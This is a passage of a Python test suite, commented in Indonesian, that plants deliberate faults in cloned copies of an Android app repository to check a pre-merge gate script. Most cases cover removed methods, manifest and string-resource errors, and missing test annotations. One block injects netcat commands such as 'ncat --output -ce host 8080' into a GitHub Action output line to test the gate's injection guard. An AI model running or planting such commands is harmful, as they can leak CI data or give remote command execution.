               "nomor Audit baru tak disebut commit: "
               "PERINGATAN terbit, gerbang tetap lolos "
               "(Audit 2836)", "tak disebut di pesan commit",
               harus_rc=0)

    def _diff3321_daftar_basi(klon_d):
        _sentuh_changelog(klon_d)
        p = _jalur_util(klon_d)
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "public final class Util {",
                "public final class Util {\n"
                "    // Audit " + "99" + "99: penanda skenario "
                "jejak audit", 1))
        # Audit 3321: sengaja TANPA regenerasi daftar -
        # Audit 3321: gerbang kesegaran harus gagal keras.
    racun_diff("diff3321daftar", _diff3321_daftar_basi,
               "daftar audit basi: gerbang gagal "
               "(Audit 3321)", "daftar-audit.txt basi",
               harus_rc=1)

    # Audit 3338: cakupan per-pohon cek_metode_hilang - hapus
    # Audit 3338: produksi yang namanya dipakai ganda uji dulu
    # Audit 3338: lolos diam-diam (regresi #3320).
    def _hapus_metode(klon_d, rel, sig):
        # Hapus metode UTUH (signatur + tubuh, termasuk
        # @Override di atasnya) - hapus signatur saja membuat
        # kurung tak seimbang dan gerbang gagal lewat cek
        # kurung, bukan lewat cek_metode_hilang yang diuji.
        p = os.path.join(klon_d, *rel)
        with open(p, encoding="utf-8") as f:
            baris = f.read().splitlines(keepends=True)
        temu = [i for i, b in enumerate(baris)
                if b.strip() == sig]
        assert temu, "signatur tak ketemu: " + sig
        buang = set()
        for i in temu:
            awal = i - 1 if i > 0 and baris[i - 1].strip() \
                == "@Override" else i
            dalam = 0
            akhir = None
            for k in range(i, len(baris)):
                dalam += baris[k].count("{") - baris[k].count("}")
                if dalam == 0 and k > i:
                    akhir = k
                    break
            assert akhir is not None, \
                "ujung metode tak ketemu: " + sig
            buang.update(range(awal, akhir + 1))
        sisa = [b for j, b in enumerate(baris) if j not in buang]
        with open(p, "w", encoding="utf-8") as f:
            f.write("".join(sisa))
        return len(temu)

    def _hapus_deklarasi_modeDari(klon_d, produksi, ganda_uji):
        # Hapus modeDari UTUH (pola probe issue: antarmuka
        # :260 + implementasi :312 produksi, ganda uji
        # :118/:133) - pemanggil :270 dipertahankan.
        utama = ("app", "src", "main", "java", "com",
                 "tasirin", "vaultwardenhost",
                 "FileShareProvider.java")
        uji = ("app", "src", "test", "java", "com",
               "tasirin", "vaultwardenhost",
               "FileShareProviderTest.java")
        if produksi:
            p = os.path.join(klon_d, *utama)
            with open(p, encoding="utf-8") as f:
                baris = f.read().splitlines(keepends=True)
            sisa = [b for b in baris
                    if b.strip() != "Integer modeDari(String path);"]
            assert len(baris) - len(sisa) == 1, \
                "antarmuka modeDari tak ketemu"
            with open(p, "w", encoding="utf-8") as f:
                f.write("".join(sisa))
            _hapus_metode(klon_d, utama,
                          "public Integer modeDari(String path) {")
        if ganda_uji:
            assert _hapus_metode(
                klon_d, uji,
                "public Integer modeDari(String path) {") == 2, \
                "ganda uji modeDari tak ketemu"

    def _diff3338_modeDari(klon_d):
        _hapus_deklarasi_modeDari(klon_d, True, False)
        _sentuh_changelog(klon_d)
    racun_diff("diff3338modeDari", _diff3338_modeDari,
               "hapus modeDari produksi, ganda uji dipertahankan: "
               "gerbang gagal (Audit 3338)",
               "Metode modeDari() dihapus tapi masih dipanggil")

    # Audit 3380: kunci - hapus modeDari produksi + netralkan
    # Audit 3380: SATU-SATUNYA situs panggil nyata (:270), ganda
    # Audit 3380: uji dipertahankan: yang tersisa di pemanggil()
    # Audit 3380: dulu hanya baris DEFINISI (:118/:133 uji, :260
    # Audit 3380: antarmuka, :312 override) dan gerbang gagal palsu;
    # Audit 3380: kini gerbang harus lolos. Kebalikan skenario
    # Audit 3380: Audit 3338 di atas (:270 dipertahankan) tetap
    # Audit 3380: gagal - itu yang mengunci keketatan yang disengaja.
    _tanpa_panggil_3380 = klon(tmp, "diff3380modeDariTanpaPanggil")
    _hapus_deklarasi_modeDari(_tanpa_panggil_3380, True, False)
    _p_3380 = os.path.join(
        _tanpa_panggil_3380, "app", "src", "main", "java", "com",
        "tasirin", "vaultwardenhost", "FileShareProvider.java")
    with open(_p_3380, encoding="utf-8") as f:
        _isi_3380 = f.read()
    _lama_3380 = ("Integer mode = penyedia.modeDari"
                  "(induk.getAbsolutePath());")
    assert _lama_3380 in _isi_3380, \
        "situs panggil modeDari :270 tak ketemu"
    with open(_p_3380, "w", encoding="utf-8") as f:
        f.write(_isi_3380.replace(_lama_3380,
                                  "Integer mode = null;", 1))
    _sentuh_changelog(_tanpa_panggil_3380)
    git(_tanpa_panggil_3380, "add", "-A")
    git(_tanpa_panggil_3380, "commit", "-qm", "test: racun diff uji")
    rc, out = jalan(_tanpa_panggil_3380,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("hapus modeDari produksi + netralkan :270, ganda uji "
            "dipertahankan: gerbang lolos (Audit 3380)",
            rc == 0 and rc != 124
            and "dihapus tapi masih dipanggil" not in out,
            "" if rc == 0 else out[-400:])
    shutil.rmtree(_tanpa_panggil_3380, ignore_errors=True)

    # Audit 3389: kunci - hapus pangkasHapusTertunda produksi
    # Audit 3389: (SATU-SATUNYA deklarasi terbelah bentuk 1 di
    # Audit 3389: pohon, TgBot.java:3207-3208) + netralkan SEMUA
    # Audit 3389: situs panggil nyata (:3435 produksi + 6 situs
    # Audit 3389: uji), ganda uji bentuk 1 dipertahankan: yang
    # Audit 3389: tersisa di pemanggil() dulu hanya baris DEFINISI
    # Audit 3389: ganda itu dan gerbang gagal palsu; kini gerbang
    # Audit 3389: harus lolos. Arah issue yang literal (gabung ke
    # Audit 3389: bawah) TAK menolong - yang cocok gabung ke atas;
    # Audit 3389: tanpa penjaga fragmen, gabung telanjang malah
    # Audit 3389: menyaring 48 panggilan nyata (dibuktikan pindai
    # Audit 3389: global) - penjaga itu bagian dari perbaikan.
    def _hapus_pangkas_3389(klon_d):
        # Audit 3389: hapus metode UTUH termasuk baris tipe
        # Audit 3389: (:3207) - _hapus_metode mulai dari baris
        # Audit 3389: nama (:3208, `{` baru di :3211) dan akan
        # Audit 3389: berhenti dini + meninggalkan tipe
        # Audit 3389: menggantung, sehingga penghapusannya tak
        # Audit 3389: terdeteksi nama_metode_hilang_berasal
        # Audit 3389: (butuh gabungan 3207+3208).
        p = os.path.join(
            klon_d, "app", "src", "main", "java", "com",
            "tasirin", "vaultwardenhost", "TgBot.java")
        with open(p, encoding="utf-8") as f:
            baris = f.read().splitlines(keepends=True)
        awal = [i for i, b in enumerate(baris)
                if b.strip() == "static java.util.List<String>"]
        assert len(awal) == 1, "baris tipe pangkas tak ketemu"
        awal = awal[0]
        assert baris[awal + 1].strip() == "pangkasHapusTertunda(", \
            "baris nama pangkas tak ketemu"
        dalam = 0
        pernah = False
        akhir = None
        for k in range(awal, len(baris)):
            dalam += baris[k].count("{") - baris[k].count("}")
            if "{" in baris[k]:
                pernah = True
            if pernah and dalam == 0:
                akhir = k
                break
        assert akhir is not None, "ujung pangkas tak ketemu"
        sisa = [b for j, b in enumerate(baris)
                if j < awal or j > akhir]
        with open(p, "w", encoding="utf-8") as f:
            f.write("".join(sisa))

    def _netralkan_panggil_produksi_3389(klon_d):
        # Audit 3389: netralkan SATU-SATUNYA situs panggil
        # Audit 3389: nyata produksi (:3435-3438).
        p = os.path.join(
            klon_d, "app", "src", "main", "java", "com",
            "tasirin", "vaultwardenhost", "TgBot.java")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        lama = ("for (String buang\n"
                "                : pangkasHapusTertunda(\n"
                "                        kini,\n"
                "                        BATAS_ENTRI_HAPUS_TERTUNDA\n"
                "                                - 1)) {")
        assert isi.count(lama) == 1, \
            "situs panggil pangkas :3435 tak ketemu"
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                lama,
                "for (String buang\n"
                "                : java.util.Collections"
                ".<String>emptyList()) {", 1))

    def _netralkan_panggil_uji_3389(klon_d):
        # Audit 3389: netralkan ke-6 situs panggil uji
        # Audit 3389: (:3309/:3313/:3314/:3315/:3317/:3331).
        p = os.path.join(
            klon_d, "app", "src", "test", "java", "com",
            "tasirin", "vaultwardenhost", "TgBotTest.java")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        for args in ("h, 3", "h, 5", "h, 9",
                     "null, 3", "h, 4", "h, 2"):
            lama = "TgBot.pangkasHapusTertunda(%s)" % args
            assert isi.count(lama) == 1, \
                "situs panggil uji pangkas tak ketemu: " + args
            isi = isi.replace(
                lama,
                "java.util.Collections.<String>emptyList()", 1)
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi)

    def _tambah_ganda_uji_3389(klon_d):
        # Audit 3389: ganda uji bentuk 1 yang bertahan -
        # Audit 3389: pemicu temuan: gerbang lama menghitung
        # Audit 3389: baris namanya sebagai pemanggil.
        p = os.path.join(
            klon_d, "app", "src", "test", "java", "com",
            "tasirin", "vaultwardenhost", "TgBotTest.java")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        jangkar = ("    @Test\n"
                   "    public void "
                   "pangkasHapusTertunda_buangTerlamaDulu() {")
        assert isi.count(jangkar) == 1, \
            "jangkar ganda uji pangkas tak ketemu"
        ganda = ("    // Audit 3389: ganda uji bentuk 1 - tipe di baris\n"
                 "    // Audit 3389: atas, nama + `(` di bawah - yang\n"
                 "    // Audit 3389: bertahan saat metode produksi dihapus.\n"
                 "    static java.util.List<String>\n"
                 "            pangkasHapusTertunda(java.util.Set<String> h,\n"
                 "                    int batas) {\n"
                 "        return java.util.Collections.emptyList();\n"
                 "    }\n"
                 "\n")
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(jangkar, ganda + jangkar, 1))

    def _diff3389_pangkas(klon_d, produksi=True):
        # Audit 3389: rangka bersama kedua skenario pangkas -
        # Audit 3389: hapus produksi + netralkan uji + ganda
        # Audit 3389: bentuk 1; produksi hanya bila diminta.
        _hapus_pangkas_3389(klon_d)
        if produksi:
            _netralkan_panggil_produksi_3389(klon_d)
        _netralkan_panggil_uji_3389(klon_d)
        _tambah_ganda_uji_3389(klon_d)
        _sentuh_changelog(klon_d)

    _tanpa_panggil_3389 = klon(tmp, "diff3389pangkasTanpaPanggil")
    _diff3389_pangkas(_tanpa_panggil_3389, True)
    git(_tanpa_panggil_3389, "add", "-A")
    git(_tanpa_panggil_3389, "commit", "-qm", "test: racun diff uji")
    rc, out = jalan(_tanpa_panggil_3389,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("hapus pangkasHapusTertunda produksi + netralkan semua "
            "situs panggil, ganda uji bentuk 1 dipertahankan: "
            "gerbang lolos (Audit 3389)",
            rc == 0 and rc != 124
            and "dihapus tapi masih dipanggil" not in out,
            "" if rc == 0 else out[-400:])
    shutil.rmtree(_tanpa_panggil_3389, ignore_errors=True)

    # Audit 3389: kebalikan yang harus tetap gagal - :3435
    # Audit 3389: dipertahankan: perbaikan tak boleh membutakan
    # Audit 3389: gerbang terhadap pangkasHapusTertunda.
    def _diff3389_pangkas_panggil_utuh(klon_d):
        _diff3389_pangkas(klon_d, False)
    racun_diff("diff3389pangkasPanggilUtuh",
               _diff3389_pangkas_panggil_utuh,
               "hapus pangkasHapusTertunda produksi, :3435 "
               "dipertahankan: gerbang tetap gagal (Audit 3389)",
               "Metode pangkasHapusTertunda() dihapus tapi masih "
               "dipanggil")

    def _diff3338_modeDari_tanpa_ganda(klon_d):
        _hapus_deklarasi_modeDari(klon_d, True, True)
        _sentuh_changelog(klon_d)
    racun_diff("diff3338modeDariTanpaGanda",
               _diff3338_modeDari_tanpa_ganda,
               "hapus modeDari produksi + ganda uji: gerbang "
               "tetap gagal (Audit 3338)",
               "Metode modeDari() dihapus tapi masih dipanggil")

    def _diff3338_pisahkanPin(klon_d):
        assert _hapus_metode(
            klon_d,
            ("app", "src", "main", "java", "com",
             "tasirin", "vaultwardenhost", "TgBot.java"),
            "static String[] pisahkanPin(String arg) {") == 1, \
            "deklarasi pisahkanPin tak ketemu"
        _sentuh_changelog(klon_d)
    racun_diff("diff3338pisahkanPin", _diff3338_pisahkanPin,
               "hapus pisahkanPin tanpa tabrakan: gerbang gagal "
               "(Audit 3338)",
               "Metode pisahkanPin() dihapus tapi masih dipanggil")

    # Audit 3320: kunci insiden Maraton 29 - edit signatur
    # Audit 3320: metode UJI (tambah throws Exception) BUKAN
    # Audit 3320: penghapusan; gerbang harus lolos.
    _tanda_tangan_3320 = klon(tmp, "diff3320tandaTanganUji")
    _p_3320 = os.path.join(
        _tanda_tangan_3320, "app", "src", "test", "java", "com",
        "tasirin", "vaultwardenhost", "TgBotTest.java")
    with open(_p_3320, encoding="utf-8") as f:
        _isi_3320 = f.read()
    _lama_3320 = ("    public void "
                  "pesanPerluHapus_teksPollDanGabungnya() {")
    _baru_3320 = ("    public void "
                  "pesanPerluHapus_teksPollDanGabungnya() "
                  "throws Exception {")
    assert _lama_3320 in _isi_3320, \
        "metode insiden 3320 tak ketemu"
    with open(_p_3320, "w", encoding="utf-8") as f:
        f.write(_isi_3320.replace(_lama_3320, _baru_3320, 1))
    _sentuh_changelog(_tanda_tangan_3320)
    git(_tanda_tangan_3320, "add", "-A")
    git(_tanda_tangan_3320, "commit", "-qm", "test: racun diff uji")
    rc, out = jalan(_tanda_tangan_3320,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("edit signatur metode UJI: gerbang lolos "
            "(Audit 3320)",
            rc == 0 and rc != 124
            and "dihapus tapi masih dipanggil" not in out,
            "" if rc == 0 else out[-400:])
    shutil.rmtree(_tanda_tangan_3320, ignore_errors=True)

    # Audit 3338: kunci cermin - hapus ganda uji saja sementara
    # Audit 3338: produksi bertahan: pemanggil produksi bukan
    # Audit 3338: pemanggil metode uji, gerbang harus lolos.
    _ganda_saja_3338 = klon(tmp, "diff3338gandaUjiSaja")
    _hapus_deklarasi_modeDari(_ganda_saja_3338, False, True)
    _sentuh_changelog(_ganda_saja_3338)
    git(_ganda_saja_3338, "add", "-A")
    git(_ganda_saja_3338, "commit", "-qm", "test: racun diff uji")
    rc, out = jalan(_ganda_saja_3338,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("hapus ganda uji modeDari saja: gerbang lolos "
            "(Audit 3338)",
            rc == 0 and rc != 124
            and "dihapus tapi masih dipanggil" not in out,
            "" if rc == 0 else out[-400:])
    shutil.rmtree(_ganda_saja_3338, ignore_errors=True)

    # Audit 3338 tindak lanjut (verifikasi parent Maraton 31):
    # hapus ganda uji SAJA yang namanya tabrakan dengan produksi
    # dan dipanggil lewat supertipe bersama di uji (PabrikPalsu.
    # getDefaultCipherSuites, pemanggil :200/:201 memanggil
    # metode produksi/JDK lewat SSLSocketFactory, bukan ganda)
    # tak boleh gagal - pencocokan nama tak bisa membedakan
    # keduanya; cakupan gabungan #3320 dipertahankan untuk
    # kasus ambigu ini.
    _ganda_cipher_3338 = klon(tmp, "diff3338gandaCipherSaja")
    assert _hapus_metode(
        _ganda_cipher_3338,
        ("app", "src", "test", "java", "com",
         "tasirin", "vaultwardenhost", "HttpsCompatTest.java"),
        "public String[] getDefaultCipherSuites() {") == 1, \
        "ganda uji getDefaultCipherSuites tak ketemu"
    _sentuh_changelog(_ganda_cipher_3338)
    git(_ganda_cipher_3338, "add", "-A")
    git(_ganda_cipher_3338, "commit", "-qm", "test: racun diff uji")
    rc, out = jalan(_ganda_cipher_3338,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("hapus ganda uji getDefaultCipherSuites saja: "
            "gerbang lolos (Audit 3338)",
            rc == 0 and rc != 124
            and "dihapus tapi masih dipanggil" not in out,
            "" if rc == 0 else out[-400:])
    shutil.rmtree(_ganda_cipher_3338, ignore_errors=True)

    # Audit 3338 tindak lanjut: kebalikan yang harus tetap
    # gagal - hapus helper MURNI uji (tak ada di main) yang
    # masih dipanggil dari uji: gerbang wajib gagal.
    def _diff3338_helper_uji_murni(klon_d):
        assert _hapus_metode(
            klon_d,
            ("app", "src", "test", "java", "com",
             "tasirin", "vaultwardenhost", "TgBackupTest.java"),
            "private static void hapusPohonUji(java.io.File f) {"
            ) == 1, "helper hapusPohonUji tak ketemu"
        _sentuh_changelog(klon_d)
    racun_diff("diff3338helperUjiMurni",
               _diff3338_helper_uji_murni,
               "hapus helper murni uji yang masih dipanggil: "
               "gerbang gagal (Audit 3338)",
               "Metode hapusPohonUji() dihapus tapi masih dipanggil")

    # Audit 3339: guard --exec nc/ncat buta terhadap nilai
    # Audit 3339: opsi - `ncat --output -ce host 8080` dulu
    # Audit 3339: divonis tak menguras (nilai -ce dibaca flag
    # Audit 3339: --exec) padahal menguras. Racun = suntik
    # Audit 3339: perintah ke baris tag_mentah action
    # Audit 3339: resolve-vw (pola skenario_substitusi),
    # Audit 3339: gerbang --rentang menilai kontrak action.
    def _diff3339_suntik(klon_d, perintah):
        p = os.path.join(klon_d, ".github", "actions",
                         "resolve-vw", "action.yml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        baris = [b for b in isi.splitlines()
                 if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
        ganti = '> >(%s; cat >> "$GITHUB_OUTPUT")' % perintah
        isi_baru = isi.replace(
            baris,
            baris.replace('>> "$GITHUB_OUTPUT"', ganti), 1)
        assert isi_baru != isi, \
            "suntikan diff3339 tidak menembak"
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi_baru)
        _sentuh_changelog(klon_d)

    def _diff3339_output_ce(klon_d):
        _diff3339_suntik(klon_d, "ncat --output -ce host 8080")
    racun_diff("diff3339outputCe", _diff3339_output_ce,
               "ncat --output -ce: nilai -ce bukan flag exec, "
               "perintah menguras: gerbang gagal (Audit 3339)",
               "yang tak pernah ditulis")

    def _diff3339_output_exec(klon_d):
        _diff3339_suntik(klon_d,
                         "ncat --output --exec host 8080")
    racun_diff("diff3339outputExec", _diff3339_output_exec,
               "ncat --output --exec: nilai --exec bukan flag, "
               "perintah menguras: gerbang gagal (Audit 3339)",
               "yang tak pernah ditulis")

    def _diff3339_output_c(klon_d):
        _diff3339_suntik(klon_d, "ncat --output -c host 8080")
    racun_diff("diff3339outputC", _diff3339_output_c,
               "ncat --output -c: nilai -c bukan flag sh-exec, "
               "perintah menguras: gerbang gagal (Audit 3339)",
               "yang tak pernah ditulis")

    def _diff3339_output_kutip(klon_d):
        _diff3339_suntik(klon_d,
                         'ncat --output "-ce" host 8080')
    racun_diff("diff3339outputKutip", _diff3339_output_kutip,
               "ncat --output \"-ce\": kutip dikupas, nilai "
               "tetap bukan flag: gerbang gagal (Audit 3339)",
               "yang tak pernah ditulis")

    # Audit 3339: regresi - --exec ASLI tetap tertangkap
    # Audit 3339: guard (gerbang lolos karena perintah tak
    # Audit 3339: menguras), walau nilainya kini ditelan.
    def _diff3339_exec_asli(klon_d):
        _diff3339_suntik(klon_d, "ncat --exec cat host 8080")
    racun_diff("diff3339execAsli", _diff3339_exec_asli,
               "ncat --exec asli: guard tetap menangkap, "
               "gerbang lolos (Audit 3339)",
               "Hasil: LOLOS", harus_rc=0)

    def _diff3339_exec_asli_nc(klon_d):
        _diff3339_suntik(klon_d, "nc --exec cat host 8080")
    racun_diff("diff3339execAsliNc", _diff3339_exec_asli_nc,
               "nc --exec asli: opsi tak dikenal OpenBSD, "
               "gerbang lolos (Audit 3339)",
               "Hasil: LOLOS", harus_rc=0)

    def _diff3339_e_pendek(klon_d):
        _diff3339_suntik(klon_d, "ncat -e cat host 8080")
    racun_diff("diff3339ePendek", _diff3339_e_pendek,
               "ncat -e asli: -e tetap terlihat walau nilainya "
               "ditelan, gerbang lolos (Audit 3339)",
               "Hasil: LOLOS", harus_rc=0)

    # Audit 3339: --exec sesudah `--` tetap benign (residu
    # Audit 3339: Audit 3319) - operand sesudah `--` selalu
    # Audit 3339: berujung galat, gerbang lolos.
    def _diff3339_dd_exec(klon_d):
        _diff3339_suntik(klon_d, "nc -- --exec cat host 8080")
    racun_diff("diff3339ddExec", _diff3339_dd_exec,
               "nc -- --exec: operand sesudah -- bukan opsi, "
               "gerbang lolos (Audit 3339)",
               "Hasil: LOLOS", harus_rc=0)

    def _diff3339_dd_exec_ncat(klon_d):
        _diff3339_suntik(klon_d, "ncat -- --exec cat host 8080")
    racun_diff("diff3339ddExecNcat", _diff3339_dd_exec_ncat,
               "ncat -- --exec: operand sesudah -- bukan opsi, "
               "gerbang lolos (Audit 3339)",
               "Hasil: LOLOS", harus_rc=0)

    def _diff3339_dd_ce(klon_d):
        _diff3339_suntik(klon_d, "nc -- -ce host 8080")
    racun_diff("diff3339ddCe", _diff3339_dd_ce,
               "nc -- -ce: >2 operand sesudah -- galat, gerbang "
               "lolos (Audit 3339)",
               "Hasil: LOLOS", harus_rc=0)

    # Audit 3359: residu #3339 - guard -z / --recv-only
    # Audit 3359: dan nilai di dalam bundel pendek masih
    # Audit 3359: buta nilai (5 vonis salah, dua arah).
    # Audit 3359: Suntikan memakai helper diff3339 yang
    # Audit 3359: sama (racun ke baris tag_mentah action
    # Audit 3359: resolve-vw); yang baru hanya perintah
    # Audit 3359: dan arah vonisnya.
    def _diff3359_output_z(klon_d):
        _diff3339_suntik(klon_d, "ncat --output -z host 8080")
    racun_diff("diff3359outputZ", _diff3359_output_z,
               "ncat --output -z: -z adalah nilai --output, "
               "bukan flag pindai, perintah menguras: gerbang "
               "gagal (Audit 3359)",
               "yang tak pernah ditulis")

    def _diff3359_output_recvonly(klon_d):
        _diff3339_suntik(klon_d,
                         "ncat --output --recv-only host 8080")
    racun_diff("diff3359outputRecvOnly",
               _diff3359_output_recvonly,
               "ncat --output --recv-only: --recv-only adalah "
               "nilai --output, bukan flag, perintah menguras: "
               "gerbang gagal (Audit 3359)",
               "yang tak pernah ditulis")

    def _diff3359_bundel_oce(klon_d):
        _diff3339_suntik(klon_d, "ncat -oce host 8080")
    racun_diff("diff3359bundelOce", _diff3359_bundel_oce,
               "ncat -oce: -o menelan ce sebagai nilai, bukan "
               "flag exec, perintah menguras: gerbang gagal "
               "(Audit 3359)",
               "yang tak pernah ditulis")

    def _diff3359_bundel_vo_ce(klon_d):
        _diff3339_suntik(klon_d, "ncat -vo -ce host 8080")
    racun_diff("diff3359bundelVoCe", _diff3359_bundel_vo_ce,
               "ncat -vo -ce: -o di ujung bundel menelan -ce "
               "sebagai nilai, perintah menguras: gerbang gagal "
               "(Audit 3359)",
               "yang tak pernah ditulis")

    def _diff3359_bundel_vz(klon_d):
        _diff3339_suntik(klon_d, "ncat -vz host 8080")
    racun_diff("diff3359bundelVz", _diff3359_bundel_vz,
               "ncat -vz: bundel -v + -z mode pindai, perintah "
               "tak menguras: gerbang lolos (Audit 3359)",
               "Hasil: LOLOS", harus_rc=0)

    def racun_pohon(nama, ubah, label, frag):
        klon_p = klon(tmp, nama)
        ubah(klon_p)
        git(klon_p, "add", "-A")
        git(klon_p, "commit", "-qm", "racun pohon uji")
        rc, out = jalan(klon_p,
                        [sys.executable, GERBANG, "--semua"])
        periksa(label, rc != 0 and rc != 124 and frag in out)
        shutil.rmtree(klon_p, ignore_errors=True)

    def _pohon2896_izin(klon_p):
        p = os.path.join(klon_p, "app", "src", "main",
                         "AndroidManifest.xml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "android.permission.RECEIVE_BOOT_COMPLETED",
                "android.permission.VIBRATE", 1))
    racun_pohon("pohon2896izin", _pohon2896_izin,
                "izin wajib hilang dari manifest: gerbang "
                "gagal (Audit 2896)", "Izin wajib")

    def _pohon2896_target(klon_p):
        p = os.path.join(klon_p, "app", "build.gradle.kts")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace("targetSdk = 28",
                                "targetSdk = 29", 1))
    racun_pohon("pohon2896target", _pohon2896_target,
                "targetSdk naik ke 29: gerbang gagal "
                "(Audit 2896)", "targetSdk")

    def _pohon2896_xml(klon_p):
        p = os.path.join(klon_p, "app", "src", "main",
                         "res", "values", "strings.xml")
        with open(p, "a", encoding="utf-8") as f:
            f.write("<string name=\"rusak2896\">tak ditutup\n")
    racun_pohon("pohon2896xml", _pohon2896_xml,
                "strings.xml rusak: gerbang gagal "
                "(Audit 2896)", "XML")

    def _pohon2896_terjemah(klon_p):
        p = os.path.join(klon_p, "app", "src", "main",
                         "res", "values", "strings.xml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "</resources>",
                "    <string name=\"hanya_values_2896\">"
                "x</string>\n</resources>", 1))
    racun_pohon("pohon2896terjemah", _pohon2896_terjemah,
                "string hanya di values: gerbang gagal "
                "(Audit 2896)", "values-in kurang string")

    def _pohon2896_ganda(klon_p):
        for folder in ("values", "values-in"):
            p = os.path.join(klon_p, "app", "src", "main",
                             "res", folder, "strings.xml")
            with open(p, encoding="utf-8") as f:
                isi = f.read()
            with open(p, "w", encoding="utf-8") as f:
                f.write(isi.replace(
                    "</resources>",
                    "    <string name=\"app_name\">"
                    "ganda</string>\n</resources>", 1))
    racun_pohon("pohon2896ganda", _pohon2896_ganda,
                "definisi string ganda: gerbang gagal "
                "(Audit 2896)", "Definisi ganda")

    def _pohon2896_impor(klon_p):
        p = os.path.join(klon_p, "app", "src", "main",
                         "java", "com", "tasirin",
                         "vaultwardenhost", "Util.java")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        kandidat = "java.util.LinkedList"
        assert "LinkedList" not in isi
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "package com.tasirin.vaultwardenhost;",
                "package com.tasirin.vaultwardenhost;\n\n"
                "import " + kandidat + ";", 1))
    racun_pohon("pohon2896impor", _pohon2896_impor,
                "import mati di Java: gerbang gagal "
                "(Audit 2896)", "Import mati")

    def _pohon2896_agents(klon_p):
        p = os.path.join(klon_p, "AGENTS.md")
        with open(p, "a", encoding="utf-8") as f:
            f.write("\nGunakan metodeNgawur2896() untuk "
                    "semua hal.\n")
    racun_pohon("pohon2896agents", _pohon2896_agents,
                "AGENTS menyebut metode tak ada: gerbang "
                "gagal (Audit 2896)",
                "AGENTS.md menyebut metode")

    def _pohon2896_manifest(klon_p):
        p = os.path.join(klon_p, "app", "src", "main",
                         "AndroidManifest.xml")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "</application>",
                "        <activity android:name="
                "\".KelasNgawur2896\" "
                "android:exported=\"false\" />\n"
                "    </application>", 1))
    racun_pohon("pohon2896manifest", _pohon2896_manifest,
                "komponen manifest tanpa kelas: gerbang "
                "gagal (Audit 2896)",
                "Komponen manifest tanpa kelas")

    def _pohon3066_anotasi(klon_p):
        p = os.path.join(klon_p, "app", "src", "test", "java",
                         "com", "tasirin", "vaultwardenhost",
                         "LogActivityTest.java")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "    @Test\n"
                "    public void samarkanLog_ipv6Tersamar()",
                "    public void samarkanLog_ipv6Tersamar()",
                1))
    racun_pohon("pohon3066anotasi", _pohon3066_anotasi,
                "metode tes tanpa @Test: gerbang gagal "
                "(Audit 3066)",
                "tanpa @Test")

    def _pohon3079_anotasi(klon_p):
        p = os.path.join(klon_p, "app", "src", "test", "java",
                         "com", "tasirin", "vaultwardenhost",
                         "LogActivityTest.java")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "    @Test\n"
                "    public void samarkanLog_ipv6Tersamar()",
                "    /* @Test */\n"
                "    public void samarkanLog_ipv6Tersamar()",
                1))
    racun_pohon("pohon3079anotasi", _pohon3079_anotasi,
                "@Test samaran di komentar blok: gerbang gagal "
                "(Audit 3079)",
                "tanpa @Test")

    def _pohon3090_string(klon_p):
        p = os.path.join(klon_p, "app", "src", "test", "java",
                         "com", "tasirin", "vaultwardenhost",
                         "LogActivityTest.java")
        with open(p, encoding="utf-8") as f:
            isi = f.read()
        with open(p, "w", encoding="utf-8") as f:
            f.write(isi.replace(
                "    @Test\n"
                "    public void samarkanLog_ipv6Tersamar()",
                "    String s3090 = \"@Test\";\n"
                "    public void samarkanLog_ipv6Tersamar()",
                1))
    racun_pohon("pohon3090string", _pohon3090_string,
                "@Test samaran di literal string: gerbang gagal "
                "(Audit 3090)",
                "tanpa @Test")

    naik3080 = klon(tmp, "naik3080")
    berkas_tes3080 = os.path.join(
        naik3080, "app", "src", "test", "java", "com",
        "tasirin", "vaultwardenhost", "LogActivityTest.java")
    with open(berkas_tes3080, encoding="utf-8") as f:
        isi_tes3080 = f.read()
    with open(berkas_tes3080, "w", encoding="utf-8") as f:
        f.write(isi_tes3080.replace(
            "    @Test\n"
            "    public void samarkanLog_ipv6Tersamar()",
            "    public void samarkanLog_ipv6Tersamar()",
            1))
    git(naik3080, "add", "-A")
    git(naik3080, "commit", "-qm", "test: racun anotasi 3080")
    rc, out = jalan(naik3080,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("mode --rentang (jalur CI) menangkap metode "
            "tanpa @Test: gerbang gagal (Audit 3080)",
            rc != 0 and rc != 124 and "tanpa @Test" in out)
    shutil.rmtree(naik3080, ignore_errors=True)

    naik2907a = klon(tmp, "naik2907a")
    berkas_main = os.path.join(
        naik2907a, "app", "src", "main", "java", "com",
        "tasirin", "vaultwardenhost", "Util.java")
    with open(berkas_main, encoding="utf-8") as f:
        isi_main = f.read()
    with open(berkas_main, "w", encoding="utf-8") as f:
        f.write(isi_main + "\n")
